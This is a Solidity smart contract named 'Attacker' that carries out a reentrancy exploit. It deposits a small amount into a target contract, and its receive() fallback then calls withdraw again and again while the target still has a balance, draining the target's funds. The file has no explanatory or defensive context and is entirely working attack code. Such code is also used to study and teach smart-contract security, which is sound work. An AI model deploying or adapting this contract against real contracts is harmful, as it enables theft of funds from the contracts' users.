// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ITarget {
    function withdraw(uint256 amount) external;
    function deposit() external payable;
}

contract Attacker {

    ITarget victim;
    uint256 public amount = 0.01 ether;

    function attack(address target) external payable {
        victim = ITarget(target);

        victim.deposit{value: amount}();
        victim.withdraw(amount);
    }

    receive() external payable {
        if (address(victim).balance >= amount) {
            victim.withdraw(amount);
        }
    }
}